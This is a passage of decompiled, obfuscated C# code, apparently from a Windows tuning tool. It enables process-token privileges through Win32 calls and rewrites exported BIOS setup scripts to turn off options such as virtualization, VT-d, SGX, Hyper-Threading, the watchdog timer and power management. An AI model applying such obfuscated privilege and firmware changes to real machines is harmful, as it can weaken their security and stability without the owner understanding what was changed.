		if (is64BitOperatingSystem && !is64BitProcess)
		{
			string text = Path.Combine(path, "Sysnative");
			if (Directory.Exists(text))
			{
				return text;
			}
		}
		return Path.Combine(path, "System32");
	}

	private static void _0008(string[] _0008)
	{
		IntPtr zero = IntPtr.Zero;
		try
		{
			if (!_0008_001A._0008(_0008_001A._0008(), 40u, out zero))
			{
				return;
			}
			foreach (string text in _0008)
			{
				if (!string.IsNullOrWhiteSpace(text) && _0008_001A._0008(null, text, out var obj))
				{
					_0002 obj2 = default(_0002);
					obj2._0008 = 1u;
					obj2._000E = default(_0003);
					obj2._000E._0008 = obj;
					obj2._000E._000E = 2u;
					_0008_001A._0008(zero, _000E: false, ref obj2, 0, IntPtr.Zero, IntPtr.Zero);
				}
			}
		}
		catch
		{
		}
		finally
		{
			if (zero != IntPtr.Zero)
			{
				_0008_001A._0008(zero);
			}
		}
	}

	private static string _0008(string _0008)
	{
		if (_0008.StartsWith("\\\\?\\", StringComparison.Ordinal))
		{
			return _0008;
		}
		return "\\\\?\\" + _0008;
	}

	[DllImport("kernel32.dll", CharSet = CharSet.Unicode, EntryPoint = "CreateFile", SetLastError = true)]
	private static extern SafeFileHandle _0008(string _0008, uint _000E, uint _0006, IntPtr _0003, uint _0002, uint _0005, IntPtr _000F);

	[DllImport("kernel32.dll", EntryPoint = "SetFileInformationByHandle", SetLastError = true)]
	private static extern bool _0008(SafeFileHandle _0008, _000E _000E, ref _0008 _0006, uint _0003);

	[DllImport("kernel32.dll", EntryPoint = "GetCurrentProcess", SetLastError = true)]
	private static extern IntPtr _0008();

	[DllImport("advapi32.dll", EntryPoint = "OpenProcessToken", SetLastError = true)]
	private static extern bool _0008(IntPtr _0008, uint _000E, out IntPtr _0006);

	[DllImport("advapi32.dll", CharSet = CharSet.Unicode, EntryPoint = "LookupPrivilegeValue", SetLastError = true)]
	private static extern bool _0008(string _0008, string _000E, out _0006 _0006);

	[DllImport("advapi32.dll", EntryPoint = "AdjustTokenPrivileges", SetLastError = true)]
	private static extern bool _0008(IntPtr _0008, bool _000E, ref _0002 _0006, int _0003, IntPtr _0002, IntPtr _0005);

	[DllImport("kernel32.dll", EntryPoint = "CloseHandle")]
	private static extern bool _0008(IntPtr _0008);

	[DllImport("kernel32.dll", EntryPoint = "Wow64DisableWow64FsRedirection", SetLastError = true)]
	private static extern bool _000E(ref IntPtr _0008);

	[DllImport("kernel32.dll", EntryPoint = "Wow64RevertWow64FsRedirection", SetLastError = true)]
	private static extern bool _000E(IntPtr _0008);
}
internal sealed class _0008_2000
{
	private object m__0008 = new object();

	private Dictionary<_0005_2001_2000, _000F_2009> _000E;

	internal _000F_2009 _0008(_0005_2001_2000 _0008)
	{
		if (_0008 == null)
		{
			throw new ArgumentNullException();
		}
		lock (this.m__0008)
		{
			if (_000E == null)
			{
				_000E = new Dictionary<_0005_2001_2000, _000F_2009>();
			}
			if (!_000E.TryGetValue(_0008, out var value))
			{
				value = new _000F_2009(_0008);
				_000E[_0008] = value;
			}
			return value;
		}
	}
}
internal abstract class _0008_2001 : IDisposable
{
	public abstract bool _0008_2001_2008_2006_2000_0008();

	public abstract bool _0008_2001_2008_2006_2000_000E();

	public abstract bool _0008_2001_2008_2006_2000_0006();

	public abstract long _0008_2001_2008_2006_2000_0008();

	public abstract long _0008_2001_2008_2006_2000_000E();

	public abstract void _0008_2001_2008_2006_2000_0008(long _0008);

	public virtual void _0008_2001_2008_2006_2000_0008()
	{
		_0008_2001_2008_2006_2000_0008(_0008: true);
		GC.SuppressFinalize(this);
	}

	public void Dispose()
	{
		this._0008_2001_2008_2006_2000_0008();
	}

	protected virtual void _0008_2001_2008_2006_2000_0008(bool _0008)
	{
	}

	public abstract void _0008_2001_2008_2006_2000_000E();

	public abstract long _0008_2001_2008_2006_2000_0008(long _0008, int _000E);

	public abstract void _0008_2001_2008_2006_2000_000E(long _0008);

	public abstract int _0008_2001_2008_2006_2000_0008(byte[] _0008, int _000E, int _0006);

	public virtual int _0008_2001_2008_2006_2000_0008()
	{
		byte[] array = new byte[1];
		if (this._0008_2001_2008_2006_2000_0008(array, 0, 1) == 0)
		{
			return -1;
		}
		return array[0];
	}

	public abstract void _0008_2001_2008_2006_2000_0008(byte[] _0008, int _000E, int _0006);

	public virtual void _0008_2001_2008_2006_2000_0008(byte _0008)
	{
		this._0008_2001_2008_2006_2000_0008(new byte[1] { _0008 }, 0, 1);
	}
}
internal sealed class _0008_2002 : _0008_2004
{
	private string m__0008;

	private bool m__000E;

	private bool _0006;

	private _0003[] _0003 = new _0003[0];

	private int _0002 = -1;

	private int _0005 = -1;

	public string _0008()
	{
		return this.m__0008;
	}

	public void _0008(string _0008)
	{
		this.m__0008 = _0008;
	}

	public bool _0008()
	{
		return this.m__000E;
	}

	public void _0008(bool _0008)
	{
		this.m__000E = _0008;
	}

	public bool _000E()
	{
		return _0006;
	}

	public void _000E(bool _0008)
	{
		_0006 = _0008;
	}

	public _0003[] _0008()
	{
		return _0003;
	}

	public void _0008(_0003[] _0008)
	{
		_0003 = _0008;
	}

	public int _0008()
	{
		return _0002;
	}

	public void _0008(int _0008)
	{
		_0002 = _0008;
	}

	public int _000E()
	{
		return _0005;
	}

	public void _000E(int _0008)
	{
		_0005 = _0008;
	}

	[SpecialName]
	public override byte _0008_2004_2008_2006_2000_0008()
	{
		return 2;
	}
}
internal static class _0008_2003
{
	private static readonly bool m__0008;

	static _0008_2003()
	{
		_0008_2003.m__0008 = _0008();
	}

	private static bool _0008()
	{
		try
		{
			if (Environment.Version.Major < 4)
			{
				return false;
			}
			Assembly assembly = typeof(_0005_200A).Assembly;
			Assembly assembly2 = typeof(SecurityCriticalAttribute).Assembly;
			bool result = false;
			object[] customAttributes = assembly.GetCustomAttributes(inherit: false);
			foreach (object obj in customAttributes)
			{
				if (obj is AllowPartiallyTrustedCallersAttribute)
				{
					result = true;
					continue;
				}
				Type type = obj.GetType();
				if (type.Assembly == assembly2 && _0006_001A._0008(588428390).Equals(type.FullName, StringComparison.Ordinal) && (byte)type.GetProperty(_0006_001A._0008(588428297)).GetValue(obj, null) != 2)
				{
					return false;
				}
			}
			return result;
		}
		catch
		{
			return false;
		}
	}

	public static bool _000E()
	{
		return _0008_2003.m__0008;
	}
}
internal abstract class _0008_2004
{
	public abstract byte _0008_2004_2008_2006_2000_0008();
}
internal sealed class _0008_2005 : _0005
{
	private new string m__0008;

	public _0008_2005()
		: base(10)
	{
	}

	public new string _0008()
	{
		return this.m__0008;
	}

	public void _0008(string _0008)
	{
		this.m__0008 = _0008;
	}

	[SpecialName]
	public override object _0005_2008_2006_2000_0008()
	{
		return _0008();
	}

	[SpecialName]
	public override void _0005_2008_2006_2000_0008(object _0008)
	{
		this._0008((string)_0008);
	}

	public override _0005 _0005_2008_2006_2000_0008(_0005 _0008)
	{
		base._0008(_0008._0008());
		switch (_0008._0008())
		{
		case 10:
			this._0008(((_0008_2005)_0008)._0008());
			break;
		case 7:
			this._0008((string)((_0008_200A)_0008)._0008());
			break;
		default:
			throw new ArgumentOutOfRangeException();
		}
		return this;
	}

	public override _0005 _0005_2008_2006_2000_0008()
	{
		_0008_2005 obj = new _0008_2005();
		obj._0008(this.m__0008);
		obj._0008(base._0008());
		return obj;
	}
}
internal sealed class _0008_2006 : _0005
{
	private new ushort m__0008;

	public _0008_2006()
		: base(16)
	{
	}

	public new ushort _0008()
	{
		return this.m__0008;
	}

	public void _0008(ushort _0008)
	{
		this.m__0008 = _0008;
	}

	[SpecialName]
	public override object _0005_2008_2006_2000_0008()
	{
		return _0008();
	}

	[SpecialName]
	public override void _0005_2008_2006_2000_0008(object _0008)
	{
		if (_0008 is short)
		{
			this._0008((ushort)(short)_0008);
		}
		else if (_0008 is int)
		{
			this._0008((ushort)(int)_0008);
		}
		else if (_0008 is long)
		{
			this._0008((ushort)(long)_0008);
		}
		else if (_0008 is uint)
		{
			this._0008((ushort)(uint)_0008);
		}
		else if (_0008 is ulong)
		{
			this._0008((ushort)(ulong)_0008);
		}
		else if (_0008 is float)
		{
			this._0008((ushort)(float)_0008);
		}
		else if (_0008 is double)
		{
			this._0008((ushort)(double)_0008);
		}
		else
		{
			this._0008(Convert.ToUInt16(_0008));
		}
	}

	public override _0005 _0005_2008_2006_2000_0008()
	{
		_0008_2006 obj = new _0008_2006();
		obj._0008(this.m__0008);
		obj._0008(base._0008());
		return obj;
	}

	public override _0005 _0005_2008_2006_2000_0008(_0005 _0008)
	{
		base._0008(_0008._0008());
		switch (_0008._0008())
		{
		case 15:
			this._0008(Convert.ToByte(((_0008_2001_2000)_0008)._0008()));
			break;
		case 12:
			this._0008(((_0002_2001_2000)_0008)._0008());
			break;
		case 26:
			this._0008((ushort)((_0006_2008)_0008)._0008());
			break;
		case 1:
			this._0008((ushort)((_000F)_0008)._0008());
			break;
		case 17:
			this._0008((ushort)((_000E_2003)_0008)._0008());
			break;
		case 16:
			this._0008(((_0008_2006)_0008)._0008());
			break;
		case 3:
			this._0008((ushort)((_000F_2008)_0008)._0008());
			break;
		case 13:
			this._0008((ushort)((_000E_2009)_0008)._0008());
			break;
		case 14:
			this._0008((ushort)((_0006_200B)_0008)._0008());
			break;
		case 19:
			this._0008(Convert.ToUInt16(((_0008_0003)_0008)._0008()));
			break;
		case 7:
			this._0008(Convert.ToUInt16(((_0008_200A)_0008)._0008()));
			break;
		case 0:
			this._0008((ushort)(int)((_0005_2003)_0008)._0008());
			break;
		case 20:
			this._0008((ushort)(uint)((_0003_2006)_0008)._0008());
			break;
		case 22:
			this._0008((ushort)((_000F_2007)_0008)._0008());
			break;
		case 8:
			this._0008((ushort)((_0005_2009)_0008)._0008());
			break;
		default:
			throw new ArgumentOutOfRangeException();
		}
		return this;
	}
}
internal sealed class _0008_2007
{
	private int m__0008;

	public int _0008()
	{
		return this.m__0008;
	}

	public void _0008(int _0008)
	{
		this.m__0008 = _0008;
	}
}
internal sealed class _0008_2008 : _0003_2004, IDisposable
{
	private static bool m__0008 = true;

	protected _000F_2002._0008 _000E;

	protected _000F_2002._0006 _0006;

	protected int _0003;

	private int _0002;

	private int _0005;

	private byte[] _000F;

	private byte[] _0008_2001;

	private bool _000E_2001;

	protected _0008_2008(bool _0008, _0002_2009 _000E)
	{
		if (_000E == null)
		{
			throw new ArgumentNullException(_0006_001A._0008(588430360));
		}
		int num = _000E._0008()._0008();
		_0003 = _0008_2008._0008(num);
		this._0008(_0008_2008._0008(num, _0008));
		this._000E(_0008_2008._000E(num, _0008));
		_000F_2002._0008(_000F_2002._0008(out this._000E, _0006_001A._0008(588428744), 0u));
		string text;
		byte[] array = _0008_2008_2008_2006_2000_0008(_000E, out text);
		_000F_2002._0008(_000F_2002._0008(this._000E, IntPtr.Zero, text, IntPtr.Zero, out _0006, array, array.Length, 64u));
	}

	public static _0008_2008 _0008(bool _0008, _0002_2009 _000E)
	{
		if (!_0008_2008.m__0008)
		{
			return null;
		}
		if (!_000E_2002._000E())
		{
			_0008_2008.m__0008 = false;
			return null;
		}
		_0008_2008 obj = null;
		try
		{
			obj = new _0008_2008(_0008, _000E);
			return obj;
		}
		catch
		{
			obj?.Dispose();
			_0008_2008.m__0008 = false;
			return null;
		}
	}

	[SpecialName]
	[CompilerGenerated]
	public int _0003_2004_2008_2006_2000_0008()
	{
		return _0002;
	}

	private void _0008(int _0008)
	{
		_0002 = _0008;
	}

	[SpecialName]
	[CompilerGenerated]
	public int _0003_2004_2008_2006_2000_000E()
	{
		return _0005;
	}

	private void _000E(int _0008)
	{
		_0005 = _0008;
	}

	private static int _0008(int _0008, bool _000E)
	{
		if (!_000E)
		{
			return (_0008 + 7) / 8;
		}
		return (_0008 - 1) / 8;
	}

	private static int _000E(int _0008, bool _000E)
	{
		if (!_000E)
		{
			return (_0008 - 1) / 8;
		}
		return (_0008 + 7) / 8;
	}

	private static int _0008(int _0008)
	{
		return (_0008 + 7) / 8;
	}

	private void _0008()
	{
		if (!_000E_2001)
		{
			_000F = new byte[_0003];
			_0008_2001 = new byte[_0003];
			_000E_2001 = true;
		}
	}

	public virtual int _0003_2004_2008_2006_2000_0008(byte[] _0008, int _000E, int _0006, byte[] _0003, int _0002, RandomNumberGenerator _0005)
	{
		this._0008();
		byte[] array = _000F;
		int num = array.Length - _0006;
		if (num > 0)
		{
			Array.Clear(array, 0, num);
		}
		Buffer.BlockCopy(_0008, _000E, array, num, _0006);
		_000F_2002._0008(_000F_2002._0008(this._0006, array, array.Length, IntPtr.Zero, _0008_2001, this._0003, out var num2, 1));
		int num3 = _0003_2004_2008_2006_2000_000E();
		int srcOffset = num2 - num3;
		Buffer.BlockCopy(_0008_2001, srcOffset, _0003, _0002, num3);
		return num3;
	}

	protected virtual byte[] _0008_2008_2008_2006_2000_0008(_0002_2009 _0008, out string _000E)
	{
		_000E = _0006_001A._0008(588428794);
		return _0008_2008._0008(_0008);
	}

	protected static byte[] _0008(_0002_2009 _0008)
	{
		int num = Marshal.SizeOf(typeof(_000F_2002._000E));
		byte[] array = new byte[num + _0008._000E()._0003() + _0008._0008()._0003()];
		_0008_2008._0008(new _000F_2002._000E
		{
			_0008 = 826364754u,
			_000E = _0008._0008()._0008(),
			_0006 = _0008._000E()._0003(),
			_0003 = _0008._0008()._0003()
		}, array, 0);
		int num2 = num;
		num2 += _0008._000E()._0008(array, num2);
		num2 += _0008._0008()._0008(array, num2);
		return array;
	}

	protected static void _0008(_000F_2002._000E _0008, byte[] _000E, int _0006)
	{
		int num = Marshal.SizeOf((object)_0008);
		if (_0006 + num > _000E.Length)
		{
			throw new ArgumentException(_0006_001A._0008(588428694));
		}
		try
		{
		}
		finally
		{
			IntPtr intPtr = Marshal.AllocHGlobal(num);
			Marshal.StructureToPtr((object)_0008, intPtr, fDeleteOld: false);
			Marshal.Copy(intPtr, _000E, _0006, num);
			Marshal.DestroyStructure(intPtr, typeof(_000F_2002._000E));
			Marshal.FreeHGlobal(intPtr);
		}
	}

	public void Dispose()
	{
		if (this._000E != null)
		{
			this._000E.Dispose();
			this._000E = null;
		}
		if (_0006 != null)
		{
			_0006.Dispose();
			_0006 = null;
		}
	}
}
internal static class _0008_2009
{
	public static byte[] _0008(object _0008, ulong _000E, _0003_2004 _0006, RandomNumberGenerator _0003)
	{
		return _0008_2009._0008(_0008_2009._0008(_0008), _0008_2009._0008(_000E), _0006, _0003);
	}

	public static byte[] _0008(byte[] _0008, byte[] _000E, _0003_2004 _0006, RandomNumberGenerator _0003)
	{
		int num = _0008.Length;
		if (num == 0)
		{
			throw new ArgumentException();
		}
		int num2 = _0006._0003_2004_2008_2006_2000_0008();
		int num3 = _0006._0003_2004_2008_2006_2000_000E();
		int num4 = num % num2;
		int num5 = (num + (num2 - 1)) / num2;
		byte[] array;
		if (num4 == 0)
		{
			array = new byte[num];
			Buffer.BlockCopy(_0008, 0, array, 0, num);
		}
		else
		{
			int num6 = _0008_2009._0008(num4);
			byte[] bytes = new _0006_2004_2000(_0008, _000E, num6).GetBytes(num2);
			if (num5 == 1)
			{
				array = bytes;
			}
			else
			{
				array = new byte[num2 * num5];
				Buffer.BlockCopy(bytes, 0, array, num2 * (num5 - 1), num2);
			}
			Buffer.BlockCopy(_0008, 0, array, 0, _0008.Length);
		}
		_000F_2001._0008(array, 0, array.Length / 4 * 4, _000E);
		byte[] array2 = new byte[_0006._0003_2004_2008_2006_2000_000E() * num5];
		for (int i = 0; i < num5; i++)
		{
			_0006._0003_2004_2008_2006_2000_0008(array, num2 * i, num2, array2, num3 * i, _0003);
		}
		return array2;
	}

	private static int _0008(int _0008)
	{
		if (_0008 < 8)
		{
			return 200;
		}
		return 1;
	}

	public static byte[] _0008(object _0008)
	{
		if (!(_0008 is sbyte b))
		{
			if (!(_0008 is byte b2))
			{
				if (!(_0008 is short num))
				{
					if (!(_0008 is ushort num2))
					{
						if (!(_0008 is int num3))
						{
							if (!(_0008 is uint num4))
							{
								if (!(_0008 is long num5))
								{
									if (!(_0008 is ulong num6))
									{
										if (!(_0008 is byte[] result))
										{
											if (!(_0008 is string s))
											{
												if (_0008 is IEnumerable enumerable)
												{
													MemoryStream memoryStream = new MemoryStream();
													foreach (object item in enumerable)
													{
														byte[] array = _0008_2009._0008(item);
														memoryStream.Write(array, 0, array.Length);
													}
													return memoryStream.ToArray();
												}
												throw new ArgumentOutOfRangeException(_0006_001A._0008(588426125));
											}
											return Encoding.Unicode.GetBytes(s);
										}
										return result;
									}
									return _0008_2009._0008(num6);
								}
								return _0008_2009._0008(num5);
							}
							return _0008_2009._0008(num4);
						}
						return _0008_2009._0008(num3);
					}
					return _0008_2009._0008(num2);
				}
				return _0008_2009._0008(num);
			}
			return new byte[1] { b2 };
		}
		return new byte[1] { (byte)b };
	}

	private static byte[] _0008(short _0008)
	{
		return _0008_2009._0008((ushort)_0008);
	}

	private static byte[] _0008(ushort _0008)
	{
		byte[] array = new byte[2];
		array[1] = (byte)_0008;
		array[0] = (byte)(_0008 >> 8);
		return array;
	}

	private static byte[] _0008(int _0008)
	{
		return _0008_2009._0008((uint)_0008);
	}

	private static byte[] _0008(uint _0008)
	{
		byte[] array = new byte[4];
		array[3] = (byte)_0008;
		array[2] = (byte)(_0008 >> 8);
		array[1] = (byte)(_0008 >> 16);
		array[0] = (byte)(_0008 >> 24);
		return array;
	}

	private static byte[] _0008(long _0008)
	{
		return _0008_2009._0008((ulong)_0008);
	}

	private static byte[] _0008(ulong _0008)
	{
		byte[] array = new byte[8];
		array[7] = (byte)_0008;
		array[6] = (byte)(_0008 >> 8);
		array[5] = (byte)(_0008 >> 16);
		array[4] = (byte)(_0008 >> 24);
		array[3] = (byte)(_0008 >> 32);
		array[2] = (byte)(_0008 >> 40);
		array[1] = (byte)(_0008 >> 48);
		array[0] = (byte)(_0008 >> 56);
		return array;
	}
}
internal sealed class _0008_200A : _0005
{
	private new object m__0008;

	public _0008_200A()
		: base(7)
	{
	}

	public new object _0008()
	{
		return this.m__0008;
	}

	public void _0008(object _0008)
	{
		this.m__0008 = _0008;
	}

	[SpecialName]
	public override object _0005_2008_2006_2000_0008()
	{
		return _0008();
	}

	[SpecialName]
	public override void _0005_2008_2006_2000_0008(object _0008)
	{
		this._0008(_0008);
	}

	public override _0005 _0005_2008_2006_2000_0008(_0005 _0008)
	{
		base._0008(_0008._0008());
		this._0008(_0008._0005_2008_2006_2000_0008());
		return this;
	}

	public override _0005 _0005_2008_2006_2000_0008()
	{
		_0008_200A obj = new _0008_200A();
		obj._0008(this.m__0008);
		((_0005)obj)._0008(base._0008());
		return obj;
	}
}
internal sealed class _0008_200B : _0008_2004
{
	private byte m__0008;

	private _0003 m__000E;

	private string _0006;

	private _0003[] _0003 = new _0003[0];

	private _0003[] _0002 = new _0003[0];

	private _0003 _0005;

	public byte _0008()
	{
		return this.m__0008;
	}

	public void _0008(byte _0008)
	{
		this.m__0008 = _0008;
	}

	public bool _0008()
	{
		return (this._0008() & 1) != 0;
	}

	public bool _000E()
	{
		return (this._0008() & 2) != 0;
	}

	public _0003 _0008()
	{
		return this.m__000E;
	}

	public void _0008(_0003 _0008)
	{
		this.m__000E = _0008;
	}

	public string _0008()
	{
		return _0006;
	}

	public void _0008(string _0008)
	{
		_0006 = _0008;
	}

	public _0003[] _0008()
	{
		return _0003;
	}

	public void _0008(_0003[] _0008)
	{
		_0003 = _0008;
	}

	public _0003[] _000E()
	{
		return _0002;
	}

	public void _000E(_0003[] _0008)
	{
		_0002 = _0008;
	}

	public _0003 _000E()
	{
		return _0005;
	}

	public void _000E(_0003 _0008)
	{
		_0005 = _0008;
	}

	[SpecialName]
	public override byte _0008_2004_2008_2006_2000_0008()
	{
		return 0;
	}
}
internal enum _000E_0003
{

}
internal enum _000E_0010
{

}
internal enum _000E_0016
{

}
public static class _000E_001A
{
	public enum _0006
	{

	}

	[Serializable]
	private sealed class _0008
	{
		public static readonly _0008 _0008 = new _0008();

		public static Comparison<KeyValuePair<int, string>> _000E;

		internal int _0008(KeyValuePair<int, string> _0008, KeyValuePair<int, string> _000E)
		{
			return _0008.Key.CompareTo(_000E.Key);
		}
	}

	public sealed class _000E
	{
		public _0006 _0008;

		public int _000E;
	}

	public static void _0008(string _0008, string _000E, Dictionary<string, _000E> _0006, List<KeyValuePair<string, _000E>> _0003)
	{
		if (!File.Exists(_0008))
		{
			return;
		}
		string[] array = File.ReadAllLines(_0008);
		List<KeyValuePair<int, string>> list = new List<KeyValuePair<int, string>>();
		_000E obj = null;
		StringBuilder stringBuilder = new StringBuilder(512);
		bool flag = false;
		foreach (string text in array)
		{
			string text2 = text.TrimStart();
			if (text2.StartsWith("Setup Question\t= "))
			{
				if (flag && stringBuilder.Length > 0)
				{
					list.Add(new KeyValuePair<int, string>(obj._000E, stringBuilder.ToString()));
					stringBuilder.Clear();
				}
				flag = false;
				obj = null;
				int num = text2.IndexOf("= ");
				if (num >= 0)
				{
					obj = _000E_001A._0008(text2.Substring(num + 2).Trim(), _0006, _0003);
				}
				if (obj != null)
				{
					flag = true;
					stringBuilder.AppendLine(text);
				}
			}
			else if (flag)
			{
				if (string.IsNullOrWhiteSpace(text))
				{
					stringBuilder.AppendLine();
					list.Add(new KeyValuePair<int, string>(obj._000E, stringBuilder.ToString()));
					stringBuilder.Clear();
					flag = false;
					obj = null;
				}
				else if (text.Contains("BIOS Default"))
				{
					stringBuilder.AppendLine(text);
				}
				else if (text.Contains("["))
				{
					stringBuilder.AppendLine(_000E_001A._0008(text, obj._0008));
				}
				else
				{
					stringBuilder.AppendLine(text);
				}
			}
		}
		if (flag && stringBuilder.Length > 0)
		{
			list.Add(new KeyValuePair<int, string>(obj._000E, stringBuilder.ToString()));
		}
		list.Sort(_000E_001A._0008._0008._0008);
		StringBuilder stringBuilder2 = new StringBuilder(array.Length * 40);
		int num2 = Math.Min(8, array.Length);
		for (int j = 0; j < num2; j++)
		{
			stringBuilder2.AppendLine(array[j]);
		}
		for (int k = 0; k < list.Count; k++)
		{
			stringBuilder2.Append(Environment.NewLine);
			stringBuilder2.Append(list[k].Value);
		}
		File.WriteAllText(_000E, stringBuilder2.ToString(), Encoding.UTF8);
	}

	private static _000E _0008(string _0008, Dictionary<string, _000E> _000E, List<KeyValuePair<string, _000E>> _0006)
	{
		if (_000E.TryGetValue(_0008, out var value))
		{
			return value;
		}
		for (int i = 0; i < _0006.Count; i++)
		{
			if (_0008.StartsWith(_0006[i].Key))
			{
				return _0006[i].Value;
			}
		}
		return null;
	}

	private static string _0008(string _0008, _0006 _000E)
	{
		bool flag = _000E_001A._0008(_0008, _000E);
		bool flag2 = _0008.Contains("*[");
		if (flag && !flag2)
		{
			return _000E_001A._0008(_0008);
		}
		if (!flag && flag2)
		{
			return _000E_001A._000E(_0008);
		}
		return _0008;
	}

	private static bool _0008(string _0008, _0006 _000E)
	{
		switch (_000E)
		{
		case (_0006)0:
			if (!_0008.Contains("]Disable"))
			{
				return _0008.Contains("]Off");
			}
			return true;
		case (_0006)1:
			if (!_0008.Contains("]Enable"))
			{
				return _0008.Contains("]Enabled");
			}
			return true;
		case (_0006)2:
			return _0008.Contains("]No Power Down");
		case (_0006)3:
			return _0008.Contains("[00]0");
		case (_0006)4:
			if (!_0008.Contains("]Disable"))
			{
				return _0008.Contains("]No Constraint");
			}
			return true;
		case (_0006)5:
			return _0008.IndexOf("]x2APIC", StringComparison.OrdinalIgnoreCase) >= 0;
		default:
			return false;
		}
	}

	private static string _0008(string _0008)
	{
		int num = _0008.IndexOf('[');
		if (num < 0)
		{
			return _0008;
		}
		if (_0008.StartsWith("Options\t="))
		{
			int num2 = _0008.IndexOf('=');
			return _0008.Substring(0, num2 + 1) + "*" + _0008.Substring(num2 + 1);
		}
		return _0008.Substring(0, num) + "*" + _0008.Substring(num);
	}

	private static string _000E(string _0008)
	{
		int num = _0008.IndexOf("*[");
		if (num < 0)
		{
			return _0008;
		}
		return _0008.Substring(0, num) + _0008.Substring(num + 1);
	}

	private static void _0008(Dictionary<string, _000E> _0008, string _000E, _0006 _0006, int _0003)
	{
		if (!_0008.ContainsKey(_000E))
		{
			_0008[_000E] = new _000E
			{
				_0008 = _0006,
				_000E = _0003
			};
		}
	}

	public static Dictionary<string, _000E> _0008(bool _0008, bool _000E, bool _0006, bool _0003, bool _0002, bool _0005, bool _000F, bool _0008_2001, bool _000E_2001, bool _0006_2001, bool _0003_2001, bool _0002_2001, bool _0005_2001, bool _000F_2001, bool _0008_2004, bool _000E_2004, bool _0006_2004, bool _0003_2004, bool _0002_2004, bool _0005_2004, bool _000F_2004, bool _0008_2006, bool _000E_2006, bool _0006_2006, bool _0003_2006, bool _0002_2006, bool _0005_2006, bool _000F_2006, bool _0008_200A, bool _000E_200A, bool _0006_200A, bool _0003_200A, bool _0002_200A, bool _0005_200A, bool _000F_200A, bool _0008_2008, bool _000E_2008, bool _0006_2008, bool _0003_2008, bool _0002_2008, bool _0005_2008, bool _000F_2008, bool _0008_2003, bool _000E_2003, bool _0006_2003, bool _0003_2003, bool _0002_2003, bool _0005_2003, bool _000F_2003, bool _0008_2002, bool _000E_2002, bool _0006_2002, bool _0003_2002, bool _0002_2002, bool _0005_2002, bool _000F_2002, bool _0008_2007, bool _000E_2007, bool _0006_2007, bool _0003_2007, bool _0002_2007)
	{
		Dictionary<string, _000E> dictionary = new Dictionary<string, _000E>(StringComparer.OrdinalIgnoreCase);
		if (_0008)
		{
			_000E_001A._0008(dictionary, "Power Down Mode", (_0006)2, 1);
			_000E_001A._0008(dictionary, "No Power Down", (_0006)2, 1);
			_000E_001A._0008(dictionary, "Power Down Enable", (_0006)2, 1);
			_000E_001A._0008(dictionary, "DDR PowerDown and Idle Counter", (_0006)2, 1);
			_000E_001A._0008(dictionary, "DDR PowerDown", (_0006)2, 1);
		}
		if (_000E)
		{
			_000E_001A._0008(dictionary, "Intel Virtualization Technology", (_0006)0, 2);
			_000E_001A._0008(dictionary, "Intel Virtualization Tech", (_0006)0, 2);
			_000E_001A._0008(dictionary, "Intel VT-D Tech", (_0006)0, 2);
			_000E_001A._0008(dictionary, "Intel (VMX) Virtualization Technology", (_0006)0, 2);
		}
		if (_0006)
		{
			_000E_001A._0008(dictionary, "OBFF", (_0006)0, 3);
		}
		if (_0003)
		{
			_000E_001A._0008(dictionary, "ClkReq for Clock", (_0006)0, 4);
			_000E_001A._0008(dictionary, "Clock Power Management", (_0006)0, 4);
			_000E_001A._0008(dictionary, "Clock Power Management(CLKREQ#)", (_0006)0, 4);
		}
		if (_0002)
		{
			_000E_001A._0008(dictionary, "ASPM", (_0006)0, 5);
			_000E_001A._0008(dictionary, "PCIe Native Power Management", (_0006)0, 5);
			_000E_001A._0008(dictionary, "EMI Link ASPM Control", (_0006)0, 5);
			_000E_001A._0008(dictionary, "FIVR Dynamic PM", (_0006)0, 5);
			_000E_001A._0008(dictionary, "Native ASPM", (_0006)0, 5);
			_000E_001A._0008(dictionary, "CPU PCIE ASPM Mode Control", (_0006)0, 5);
		}
		if (_0005)
		{
			_000E_001A._0008(dictionary, "Intel Hyper Threading Technology", (_0006)0, 6);
			_000E_001A._0008(dictionary, "Hyper-Threading", (_0006)0, 6);
		}
		if (_000F)
		{
			_000E_001A._0008(dictionary, "L1 Substates", (_0006)0, 7);
			_000E_001A._0008(dictionary, "L1 Low", (_0006)0, 7);
		}
		if (_0008_2001)
		{
			_000E_001A._0008(dictionary, "PCIE Spread Spectrum", (_0006)0, 8);
			_000E_001A._0008(dictionary, "PCIe Spread Spectrum Clocking", (_0006)0, 8);
		}
		if (_000E_2001)
		{
			_000E_001A._0008(dictionary, "EC Low Power Mode", (_0006)0, 9);
		}
		if (_0006_2001)
		{
			_000E_001A._0008(dictionary, "Intel RMT State", (_0006)0, 10);
		}
		if (_0003_2001)
		{
			_000E_001A._0008(dictionary, "Energy Efficient P-state", (_0006)0, 11);
		}
		if (_0002_2001)
		{
			_000E_001A._0008(dictionary, "LTR", (_0006)0, 12);
		}
		if (_0005_2001)
		{
			_000E_001A._0008(dictionary, "Energy Efficient Turbo", (_0006)0, 13);
		}
		if (_000F_2001)
		{
			_000E_001A._0008(dictionary, "HID Event Filter Driver", (_0006)0, 14);
		}
		if (_0008_2004)
		{
			_000E_001A._0008(dictionary, "ACPI D3Cold Support", (_0006)0, 15);
		}
		if (_000E_2004)
		{
			_000E_001A._0008(dictionary, "WDT Enable", (_0006)0, 16);
		}
		if (_0006_2004)
		{
			_000E_001A._0008(dictionary, "USB S5 Wakeup Support", (_0006)0, 17);
		}
		if (_0003_2004)
		{
			_000E_001A._0008(dictionary, "PCH Cross Throttling", (_0006)0, 18);
		}
		if (_0002_2004)
		{
			_000E_001A._0008(dictionary, "Intel Adaptive Thermal Monitor", (_0006)0, 19);
		}
		if (_0005_2004)
		{
			_000E_001A._0008(dictionary, "FIVR Spread Spectrum", (_0006)0, 20);
		}
		if (_000F_2004)
		{
			_000E_001A._0008(dictionary, "Aggressive LPM Support", (_0006)0, 21);
		}
		if (_0008_2006)
		{
			_000E_001A._0008(dictionary, "Software Guard Extensions (SGX)", (_0006)0, 22);
			_000E_001A._0008(dictionary, "Software Guard Extensions", (_0006)0, 22);
			_000E_001A._0008(dictionary, "SGX", (_0006)0, 22);
		}
		if (_000E_2006)
		{
			_000E_001A._0008(dictionary, "Pcie Pll SSC", (_0006)0, 23);
		}
		if (_0006_2006)
		{
			_000E_001A._0008(dictionary, "Active E-Cores", (_0006)3, 24);
			_000E_001A._0008(dictionary, "Active Efficient Cores", (_0006)3, 24);
			_000E_001A._0008(dictionary, "No. of CPU E-Cores Enabled", (_0006)3, 24);
		}
		if (_0003_2006)
		{
			_000E_001A._0008(dictionary, "PCI Delay Optimization", (_0006)1, 25);
		}
		if (_0002_2006)
		{
